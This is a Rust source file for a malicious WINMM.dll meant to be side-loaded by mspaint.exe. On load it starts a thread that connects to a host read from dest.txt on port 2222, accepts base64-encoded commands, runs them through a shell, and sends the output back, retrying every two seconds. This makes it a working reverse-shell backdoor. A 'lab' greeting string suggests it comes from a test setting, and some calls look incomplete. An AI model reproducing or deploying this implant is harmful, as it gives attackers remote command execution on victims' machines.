// shim.rs — clean Rust port of shim.cpp
// WINMM.dll payload for ocbridge: connects to the phone, receives base64
// commands, executes them via cmd.exe, returns base64-encoded output.

#![allow(non_snake_case)]
#![cfg(windows)]
use std::ffi::c_void;
use std::fs;
use std::io::{Read, Write};
use std::net::{TcpStream, ToSocketAddrs};
use std::thread;
use std::time::Duration;

use base64::{Engine as _, engine::general_purpose};
use windows_sys::Win32::Foundation::HINSTANCE;
use windows_sys::Win32::System::LibraryLoader::DisableThreadLibraryCalls;
use windows_sys::Win32::System::SystemServices::DLL_PROCESS_ATTACH;
use windows_sys::Win32::System::Threading::CreateThread;

const MARK: &str = "CAND:mspaint_winmm:";

// --- Helpers ---

fn send_all(stream: &mut TcpStream, data: &[u8]) -> bool {
    let mut sent = 0;
    while sent < data.len() {
        match stream.write(&data[sent..]) {
            Ok(n) if n > 0 => sent += n,
            _ => return false,
        }
    }
    true
}

fn read_file(path: &str) -> Option<String> {
    fs::read_to_string(path).ok()
}

fn get_gateway() -> Option<String> {
    // On Windows, use route table. Simplified: return None, caller handles.
    None
}

fn run_command(cmd: &str) -> String {
    let tmp_dir = ".\\tmp";
    let _ = fs::create_dir_all(tmp_dir);

    let output = execute::shell(cmd).output();

    match output {
        Ok(o) => {
            let mut result = String::from(MARK);
            result.push_str(&String::from_utf8_lossy(&o.stdout));
            result.push_str("\n--stderr--\n");
            result.push_str(&String::from_utf8_lossy(&o.stderr));
            result
        }
        Err(e) => format!("{}ERROR: {}", MARK, e),
    }
}

fn bridge_session() {
    // Read destination
    let dest = read_file("dest.txt")
        .map(|s| s.trim().to_string())
        .or_else(get_gateway)
        .unwrap_or_else(|| "127.0.0.1".to_string());

    println!("CONNECTING TO ADDRESS: {}", dest);

    // Resolve address (handles IP literals, DNS, LLMNR)
    let addr_str = format!("{}:2222", dest);
    let socket_addr = match addr_str.to_socket_addrs() {
        Ok(mut addrs) => match addrs.next() {
            Some(a) => a,
            None => {
                eprintln!("No address resolved");
                return;
            }
        },
        Err(e) => {
            eprintln!("Resolve failed: {}", e);
            return;
        }
    };

    let mut stream = match TcpStream::connect(socket_addr) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("Connect failed: {}", e);
            return;
        }
    };

    // Greet
    if !send_all(&mut stream, b"ocbridge-lab-2026\n") {
        return;
    }

    // Serve commands
    let mut line_buf = String::new();
    let mut byte = [0u8; 1];
    loop {
        line_buf.clear();
        // Read one line
        loop {
            match stream.read(&mut byte) {
                Ok(1) => {
                    if byte[0] == b'\n' {
                        break;
                    }
                    if byte[0] != b'\r' {
                        line_buf.push(byte[0] as char);
                    }
                }
                _ => return, // EOF or error
            }
        }

        if line_buf.is_empty() {
            continue;
        }

        let cmd = general_purpose::STANDARD
            .decode(&line_buf)
            .unwrap_or_default();
        if cmd.is_empty() {
            continue;
        }
        let cmd_str = String::from_utf8_lossy(&cmd);

        let output = run_command(&cmd_str);
        let encoded = general_purpose::STANDARD.encode(output.as_bytes());
        let mut reply = encoded;
        reply.push('\n');

        if !send_all(&mut stream, reply.as_bytes()) {
            return;
        }
    }
}

#[unsafe(no_mangle)]
pub extern "system" fn DllMain(inst: HINSTANCE, reason: u32, _reserved: *mut c_void) -> i32 {
    if reason != DLL_PROCESS_ATTACH {
        return 1;
    };
    unsafe {
        DisableThreadLibraryCalls(inst);
        CreateThread(
            core::ptr::null(),
            0,
            Some(worker_thread),
            core::ptr::null(),
            0,
            core::ptr::null_mut(),
        )
    };
    unsafe extern "system" fn worker_thread(_: *mut c_void) -> u32 {
        // Worker loop: one session at a time, 2s pause between attempts
        loop {
            bridge_session();
            thread::sleep(Duration::from_secs(2));
        }
    }
    return 1;
}

// `mspaint.exe` will crash unless this shim method is attached with the DLL.
#[unsafe(no_mangle)]
pub extern "system" fn timeGetTime() {}
